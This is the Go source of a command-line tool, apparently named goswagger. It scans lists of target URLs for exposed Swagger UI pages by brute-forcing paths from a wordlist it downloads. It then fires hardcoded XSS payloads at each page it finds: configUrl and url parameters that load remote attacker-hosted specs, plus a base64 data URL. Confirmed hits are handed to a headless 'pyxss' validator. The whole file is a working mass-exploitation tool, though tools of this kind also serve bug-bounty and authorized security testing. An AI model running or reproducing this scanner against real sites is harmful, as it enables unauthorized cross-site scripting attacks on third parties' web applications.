package main

import (
	"bufio"
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"os/signal"
	"os/user"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/rix4uni/goswagger/banner"
	"github.com/spf13/pflag"
)

// ANSI color codes
const (
	colorRed    = "\033[31m"
	colorGreen  = "\033[32m"
	colorYellow = "\033[33m"
	colorReset  = "\033[0m"
)

// Swagger UI indicators to check in response body
var swaggerIndicators = []string{
	"Swagger UI",
	"SwaggerUIBundle",
	"swagger-ui.css\">",
	"id=\"swagger-ui\"",
}

// XSS payloads to test on found Swagger UI endpoints
var xssPayloads = []string{
	"?configUrl=https://raw.githubusercontent.com/rix4uni/swagger-xss/main/swagger.json",
	"?url=https://raw.githubusercontent.com/rix4uni/swagger-xss/main/swagger.yaml",
	"?configUrl=data:text/html;base64,ewoidXJsIjoiaHR0cHM6Ly9leHViZXJhbnQtaWNlLnN1cmdlLnNoL3Rlc3QueWFtbCIKfQ==",
}

const wordlistURL = "https://raw.githubusercontent.com/rix4uni/WordList/refs/heads/main/technologies/swagger-ui/swagger-ui.txt"

func main() {
	// Parse command-line flags
	var timeout int
	var concurrent int
	var wordlistPath string
	var silent bool
	var version bool
	var noColor bool
	var verbose bool
	var noResume bool

	pflag.IntVar(&timeout, "timeout", 30, "HTTP request timeout in seconds")
	pflag.IntVar(&concurrent, "concurrent", 50, "Number of concurrent URL scans")
	
	// Get default wordlist path
	defaultWordlistPath, err := getDefaultWordlistPath()
	if err != nil {
		fmt.Fprintf(os.Stderr, "Error getting default wordlist path: %v\n", err)
		os.Exit(1)
	}
	
	pflag.StringVar(&wordlistPath, "wordlist", defaultWordlistPath, "Path to wordlist file")
	pflag.BoolVar(&silent, "silent", false, "Silent mode")
	pflag.BoolVar(&version, "version", false, "Print the version of the tool and exit")
	pflag.BoolVar(&noColor, "nc", false, "Disable colored output")
	pflag.BoolVar(&noResume, "no-resume", false, "Disable resume functionality and start scanning fresh")
	pflag.BoolVar(&verbose, "verbose", false, "Show verbose output (wordlist download messages)")
	pflag.Parse()

	if version {
		banner.PrintBanner()
		banner.PrintVersion()
		os.Exit(0)
	}

	if !silent {
		banner.PrintBanner()
	}

	// Ensure wordlist exists, download if needed
	if err := ensureWordlistExists(wordlistPath, verbose); err != nil {
		fmt.Fprintf(os.Stderr, "Error ensuring wordlist exists: %v\n", err)
		os.Exit(1)
	}

	// Read wordlist
	wordlist, err := readWordlist(wordlistPath)
	if err != nil {
		fmt.Fprintf(os.Stderr, "Error reading wordlist: %v\n", err)
		os.Exit(1)
	}

	if len(wordlist) == 0 {
		fmt.Fprintf(os.Stderr, "Error: wordlist is empty\n")
		os.Exit(1)
	}

	// Read URLs from stdin
	urls, err := readURLsFromStdin()
	if err != nil {
		fmt.Fprintf(os.Stderr, "Error reading URLs: %v\n", err)
		os.Exit(1)
	}

	if len(urls) == 0 {
		return
	}

	// Resume state setup
	cwd, _ := os.Getwd()
	resumePath := filepath.Join(cwd, "resume.cfg")
	start := 0
	if noResume {
		_ = deleteResume(resumePath)
		if !silent {
			fmt.Fprintln(os.Stderr, "Starting fresh; resume disabled (--no-resume)")
		}
	} else {
		s, _ := loadResume(resumePath)
		start = s
		if start > 0 && !silent {
			fmt.Fprintf(os.Stderr, "Resuming from scanned=%d (skipping %d items)\n", start, start)
		}
	}

	// Context and interrupt handling
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, os.Interrupt)
	interrupted := false
	go func() {
		<-sigCh
		interrupted = true
		fmt.Fprintln(os.Stderr, "\nInterrupt received. Cancelling pending tasks and saving progress...")
		cancel()
	}()

	// Ensure resume file exists immediately when resume is enabled
	if !noResume {
		_ = saveResume(resumePath, start)
	}

	total := len(urls)
	if !noResume && start >= total {
		if !silent {
			fmt.Fprintln(os.Stderr, "Nothing to do; all items already scanned. Use --no-resume to start over.")
		}
		_ = deleteResume(resumePath)
		return
	}

	var collector urlCollector
	_, nextGlobal := processURLsConcurrently(ctx, urls, wordlist, timeout, concurrent, noColor, resumePath, 0, start, &collector)

	foundURLs := collector.snapshot()
	if len(foundURLs) > 0 {
		runPyxssValidation(foundURLs, noColor)
	}

	if nextGlobal >= total && !interrupted {
		_ = deleteResume(resumePath)
	}
	if interrupted {
		fmt.Fprintln(os.Stderr, "Progress saved to resume.cfg. Re-run the same command to resume, or use --no-resume to start over.")
	}
}

func getDefaultWordlistPath() (string, error) {
	usr, err := user.Current()
	if err != nil {
		return "", fmt.Errorf("error getting current user: %w", err)
	}
	return filepath.Join(usr.HomeDir, ".config", "goswagger", "wordlists.txt"), nil
}

func ensureWordlistExists(wordlistPath string, verbose bool) error {
	// Check if file exists
	if _, err := os.Stat(wordlistPath); err == nil {
		return nil // File exists
	}

	// File doesn't exist, create directory and download
	dir := filepath.Dir(wordlistPath)
	if err := os.MkdirAll(dir, 0755); err != nil {
		return fmt.Errorf("error creating directory %s: %w", dir, err)
	}

	// Download wordlist
	if verbose {
		fmt.Fprintf(os.Stderr, "Downloading wordlist from %s...\n", wordlistURL)
	}
	resp, err := http.Get(wordlistURL)
	if err != nil {
		return fmt.Errorf("error downloading wordlist: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return fmt.Errorf("error downloading wordlist: HTTP %d", resp.StatusCode)
	}

	// Create file and write content
	file, err := os.Create(wordlistPath)
	if err != nil {
		return fmt.Errorf("error creating wordlist file: %w", err)
	}
	defer file.Close()

	if _, err := io.Copy(file, resp.Body); err != nil {
		return fmt.Errorf("error writing wordlist file: %w", err)
	}

	if verbose {
		fmt.Fprintf(os.Stderr, "Wordlist downloaded to %s\n", wordlistPath)
	}
	return nil
}

func readWordlist(path string) ([]string, error) {
	var wordlist []string
	file, err := os.Open(path)
	if err != nil {
		return nil, fmt.Errorf("error opening wordlist file: %w", err)
	}
	defer file.Close()

	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line != "" {
			wordlist = append(wordlist, line)
		}
	}

	if err := scanner.Err(); err != nil {
		return nil, fmt.Errorf("error reading wordlist: %w", err)
	}

	return wordlist, nil
}

func readURLsFromStdin() ([]string, error) {
	var urls []string
	scanner := bufio.NewScanner(os.Stdin)
	for scanner.Scan() {
		urlStr := strings.TrimSpace(scanner.Text())
		if urlStr != "" {
			urls = append(urls, urlStr)
		}
	}

	if err := scanner.Err(); err != nil {
		return nil, fmt.Errorf("error reading URLs: %w", err)
	}

	return urls, nil
}

type workItem struct {
	index int
	value string
}

// urlCollector gathers XSS payload URLs found during scanning for pyxss validation.
type urlCollector struct {
	mu   sync.Mutex
	urls []string
}

func (c *urlCollector) add(u string) {
	if c == nil {
		return
	}
	c.mu.Lock()
	c.urls = append(c.urls, u)
	c.mu.Unlock()
}

func (c *urlCollector) snapshot() []string {
	if c == nil {
		return nil
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	return append([]string(nil), c.urls...)
}

func processURLsConcurrently(ctx context.Context, urls []string, wordlist []string, timeout int, concurrent int, noColor bool, resumePath string, base int, startLocal int, collector *urlCollector) (bool, int) {
	if startLocal >= len(urls) {
		return true, base + startLocal
	}

	workCh := make(chan workItem, concurrent)
	doneCh := make(chan int, concurrent*2)
	var wg sync.WaitGroup

	// Mutex for thread-safe output and domain tracking
	var outputMutex sync.Mutex
	matchedDomains := make(map[string]bool)

	for i := 0; i < concurrent; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for wi := range workCh {
				if ctx.Err() != nil {
					return
				}
				completed := testURLWithWordlist(ctx, wi.value, wordlist, time.Duration(timeout)*time.Second, &outputMutex, matchedDomains, collector)
				if completed {
					select {
					case doneCh <- wi.index:
					case <-ctx.Done():
						return
					}
				}
			}
		}()
	}

	go func() {
		for i := startLocal; i < len(urls); i++ {
			if ctx.Err() != nil {
				break
			}
			wi := workItem{index: i, value: urls[i]}
			select {
			case workCh <- wi:
			case <-ctx.Done():
				close(workCh)
				return
			}
		}
		close(workCh)
	}()

	nextLocal := startLocal
	pending := make(map[int]struct{})
	collectorDone := make(chan struct{})
	go func() {
		defer close(collectorDone)
		for idx := range doneCh {
			pending[idx] = struct{}{}
			for {
				if _, ok := pending[nextLocal]; ok {
					delete(pending, nextLocal)
					nextLocal++
					_ = saveResume(resumePath, base+nextLocal)
				} else {
					break
				}
			}
		}
	}()

	wg.Wait()
	close(doneCh)
	<-collectorDone

	completedAll := nextLocal >= len(urls)
	return completedAll, base + nextLocal
}

func formatFound(noColor bool, url string) string {
	if noColor {
		return fmt.Sprintf("FOUND: %s", url)
	}
	return fmt.Sprintf("%sFOUND: %s%s", colorRed, url, colorReset)
}

func extractDomain(urlStr string) string {
	// Normalize URL first
	if !strings.HasPrefix(urlStr, "http://") && !strings.HasPrefix(urlStr, "https://") {
		urlStr = "https://" + urlStr
	}

	parsedURL, err := url.Parse(urlStr)
	if err != nil {
		// If parsing fails, try to extract domain manually
		urlStr = strings.TrimPrefix(urlStr, "http://")
		urlStr = strings.TrimPrefix(urlStr, "https://")
		if idx := strings.Index(urlStr, "/"); idx != -1 {
			return urlStr[:idx]
		}
		return urlStr
	}

	return parsedURL.Hostname()
}

func normalizeURL(urlStr string) string {
	// Remove trailing slash if present
	urlStr = strings.TrimRight(urlStr, "/")

	// If no protocol, we'll try https first, then http
	if !strings.HasPrefix(urlStr, "http://") && !strings.HasPrefix(urlStr, "https://") {
		return urlStr // Return without protocol, we'll handle it in testURL
	}
	return urlStr
}

func isSwaggerUI(body string) bool {
	for _, indicator := range swaggerIndicators {
		if strings.Contains(body, indicator) {
			return true
		}
	}
	return false
}

func testURLWithWordlist(ctx context.Context, baseURL string, wordlist []string, timeout time.Duration, outputMutex *sync.Mutex, matchedDomains map[string]bool, collector *urlCollector) bool {
	// Normalize base URL
	baseURL = normalizeURL(baseURL)

	// Extract domain for tracking
	domain := extractDomain(baseURL)

	// Check if domain already matched
	outputMutex.Lock()
	if matchedDomains[domain] {
		outputMutex.Unlock()
		return true // Skip this domain, already found Swagger UI
	}
	outputMutex.Unlock()

	// Try both https and http if no protocol is specified
	protocolsToTry := []string{}
	if !strings.HasPrefix(baseURL, "http://") && !strings.HasPrefix(baseURL, "https://") {
		protocolsToTry = []string{"https://", "http://"}
	} else {
		protocolsToTry = []string{""}
	}

	// Test each wordlist entry
	for _, wordlistPath := range wordlist {
		// Check again if domain was matched (another goroutine might have found it)
		outputMutex.Lock()
		if matchedDomains[domain] {
			outputMutex.Unlock()
			return true // Skip remaining wordlist entries
		}
		outputMutex.Unlock()

		// Try each protocol
		for _, protocol := range protocolsToTry {
			if ctx.Err() != nil {
				return false
			}
			var testURLStr string
			if protocol != "" {
				// Construct URL properly
				base := strings.TrimRight(baseURL, "/")
				path := strings.TrimLeft(wordlistPath, "/")
				if path != "" {
					testURLStr = protocol + base + "/" + path
				} else {
					testURLStr = protocol + base
				}
			} else {
				base := strings.TrimRight(baseURL, "/")
				path := strings.TrimLeft(wordlistPath, "/")
				if path != "" {
					testURLStr = base + "/" + path
				} else {
					testURLStr = base
				}
			}

			// Create HTTP client with configurable timeout and allow 1 redirect
			client := &http.Client{
				Timeout: timeout,
				CheckRedirect: func(req *http.Request, via []*http.Request) error {
					// Allow only 1 redirect (len(via) is the number of redirects already followed)
					if len(via) >= 1 {
						return http.ErrUseLastResponse
					}
					return nil // Follow the first redirect
				},
			}

			// Make HTTP GET request
			req, err := http.NewRequestWithContext(ctx, http.MethodGet, testURLStr, nil)
			if err != nil {
				if ctx.Err() != nil {
					return false
				}
				if protocol == "https://" {
					continue
				}
				continue
			}
			resp, err := client.Do(req)
			if err != nil {
				// If https failed, try http
				if protocol == "https://" {
					continue
				}
				// Skip errors silently
				continue // Try next wordlist entry
			}

			// Get final URL after redirect (if any)
			finalURL := resp.Request.URL.String()

			// Read response body
			body, err := io.ReadAll(resp.Body)
			resp.Body.Close()
			if err != nil {
				if protocol == "https://" {
					continue
				}
				continue
			}

			// Check if status code is 2xx or 3xx
			statusCode := resp.StatusCode
			isValidStatus := (statusCode >= 200 && statusCode < 300) || (statusCode >= 300 && statusCode < 400)

			if isValidStatus && isSwaggerUI(string(body)) {
				// Found Swagger UI!
				outputMutex.Lock()
				matchedDomains[domain] = true // Mark domain as matched
				outputMutex.Unlock()
				
				// Collect XSS payload URLs for pyxss validation
				testXSSPayloads(ctx, finalURL, timeout, collector)
                
				return true // Found Swagger UI for this domain, skip remaining wordlist entries
			}
			// Not found - skip silently

			// If https worked (got a response), don't try http
			if protocol == "https://" {
				break // Break out of protocol loop, continue with next wordlist entry
			}
		}

		// Check if domain was matched by another goroutine
		outputMutex.Lock()
		if matchedDomains[domain] {
			outputMutex.Unlock()
			return true // Skip remaining wordlist entries
		}
		outputMutex.Unlock()
	}
	return true
}

func testXSSPayloads(ctx context.Context, baseURL string, timeout time.Duration, collector *urlCollector) {
	// Create HTTP client with configurable timeout and allow 1 redirect
	client := &http.Client{
		Timeout: timeout,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			// Allow only 1 redirect
			if len(via) >= 1 {
				return http.ErrUseLastResponse
			}
			return nil // Follow the first redirect
		},
	}

	// Test each XSS payload
	for _, payload := range xssPayloads {
		// Construct URL with payload
		var testURL string
		if strings.Contains(baseURL, "?") {
			// URL already has query parameters, append with &
			testURL = baseURL + "&" + strings.TrimPrefix(payload, "?")
		} else {
			// No query parameters, append payload as-is
			testURL = baseURL + payload
		}

		// Make HTTP GET request
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, testURL, nil)
		if err != nil {
			continue
		}
		resp, err := client.Do(req)
		if err != nil {
			continue // Skip on error
		}

		// Get final URL after redirect (if any)
		finalURL := resp.Request.URL.String()

		// Read response body
		body, err := io.ReadAll(resp.Body)
		resp.Body.Close()
		if err != nil {
			continue
		}

		// Check if status code is 2xx or 3xx
		statusCode := resp.StatusCode
		isValidStatus := (statusCode >= 200 && statusCode < 300) || (statusCode >= 300 && statusCode < 400)

		if isValidStatus && isSwaggerUI(string(body)) {
			// Found Swagger UI with XSS payload, collect for pyxss validation
			collector.add(finalURL)
		}
	}
}

func runPyxssValidation(urls []string, noColor bool) {
	if len(urls) == 0 {
		return
	}

	path, err := exec.LookPath("pyxss")
	if err != nil {
		fmt.Fprintln(os.Stderr, "Error: pyxss not found in PATH. Install it from https://github.com/rix4uni/pyxss")
		for _, u := range urls {
			fmt.Println(formatFound(noColor, u))
		}
		return
	}

	args := []string{"--silent", "--headless"}
	if noColor {
		args = append(args, "--no-color")
	}

	cmd := exec.Command(path, args...)
	stdin, err := cmd.StdinPipe()
	if err != nil {
		fmt.Fprintf(os.Stderr, "Error creating pyxss stdin: %v\n", err)
		return
	}
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr

	if err := cmd.Start(); err != nil {
		fmt.Fprintf(os.Stderr, "Error starting pyxss: %v\n", err)
		return
	}

	for _, u := range urls {
		fmt.Fprintln(stdin, u)
	}
	stdin.Close()

	_ = cmd.Wait()
}

// Resume helpers
func loadResume(path string) (int, error) {
	f, err := os.Open(path)
	if err != nil {
		return 0, err
	}
	defer f.Close()
	scanner := bufio.NewScanner(f)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if strings.HasPrefix(line, "scanned=") {
			val := strings.TrimPrefix(line, "scanned=")
			n, err := strconv.Atoi(strings.TrimSpace(val))
			if err == nil && n >= 0 {
				return n, nil
			}
		}
	}
	if err := scanner.Err(); err != nil {
		return 0, err
	}
	return 0, nil
}

func saveResume(path string, scanned int) error {
	dir := filepath.Dir(path)
	if err := os.MkdirAll(dir, 0755); err != nil {
		return err
	}
	tmp := path + ".tmp"
	data := []byte(fmt.Sprintf("scanned=%d\n", scanned))
	if err := os.WriteFile(tmp, data, 0644); err != nil {
		return err
	}
	if _, err := os.Stat(path); err == nil {
		_ = os.Remove(path)
	}
	return os.Rename(tmp, path)
}

func deleteResume(path string) error {
	if _, err := os.Stat(path); err == nil {
		return os.Remove(path)
	}
	return nil
}

